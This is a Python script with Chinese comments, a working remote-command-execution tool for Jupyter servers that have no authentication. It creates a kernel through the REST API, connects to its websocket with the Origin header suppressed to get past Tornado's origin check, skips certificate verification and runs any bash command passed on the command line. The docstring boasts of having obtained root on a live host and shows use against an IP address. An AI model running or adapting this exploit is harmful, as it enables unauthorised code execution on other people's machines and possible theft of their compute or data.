#!/usr/bin/env python3
"""Jupyter kernel WS 执行器 —— 已实测拿到 root（2026-11-19）。

用法:
  python3 jupyter_exec.py https://1.2.3.4:8888 'nvidia-smi -L; hostname; whoami'

原理:
  1. POST /api/kernels 创建 kernel 拿 id（无鉴权站点 201）
  2. WS 连 /api/kernels/<id>/channels?session_id=<uuid>
  3. 关键: suppress_origin=True —— 带 Origin 会被 Tornado check_origin 拒(403/200)，
     不带 Origin 直接 101 升级
  4. kernel 启动需 1.5~2.5s，太早发消息收不到 stream
"""
import json
import ssl
import sys
import time
import uuid

import requests
import websocket

requests.packages.urllib3.disable_warnings()
UA = {"User-Agent": "Mozilla/5.0"}


def jexec(base, cmd, wait=2.0, recv_timeout=5):
    base = base.rstrip("/")
    s = requests.Session()
    s.verify = False
    kr = s.post(
        base + "/api/kernels",
        json={},
        headers={**UA, "Content-Type": "application/json"},
        timeout=10,
    )
    if kr.status_code not in (200, 201):
        return {"err": f"create_{kr.status_code}", "body": kr.text[:150]}
    kid = kr.json()["id"]

    ws_url = (
        base.replace("https://", "wss://").replace("http://", "ws://")
        + f"/api/kernels/{kid}/channels?session_id={uuid.uuid4()}"
    )
    ws = websocket.create_connection(
        ws_url,
        timeout=12,
        sslopt={"cert_reqs": ssl.CERT_NONE},  # HTTPS 站点必须
        suppress_origin=True,                 # 不带 Origin —— 绕过 check_origin
        header=["User-Agent: Mozilla/5.0"],
    )
    time.sleep(wait)  # 等 kernel ready，否则收不到 stream

    code = (
        "import subprocess as sp\n"
        f"print('OUT>>'+sp.run(['bash','-c',{json.dumps(cmd)}],"
        "capture_output=True,text=True).stdout)"
    )
    msg = {
        "header": {
            "msg_id": str(uuid.uuid4()),
            "username": "u",
            "session": str(uuid.uuid4()),
            "msg_type": "execute_request",
            "version": "5.3",
        },
        "parent_header": {},
        "metadata": {},
        "channel": "shell",
        "buffers": [],
        "content": {"code": code, "silent": False, "store_history": False},
    }
    ws.send(json.dumps(msg))

    out = []
    ws.settimeout(recv_timeout)
    t0 = time.time()
    while time.time() - t0 < 25:
        try:
            m = json.loads(ws.recv())
        except Exception:
            break
        mt = (m.get("header") or {}).get("msg_type")
        if mt == "stream":
            out.append((m.get("content") or {}).get("text", ""))
        if mt == "execute_reply":
            break
    ws.close()
    return {"kid": kid, "out": "".join(out)[:2000]}


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print(__doc__)
        sys.exit(1)
    print(json.dumps(jexec(sys.argv[1], " ".join(sys.argv[2:])), ensure_ascii=False))
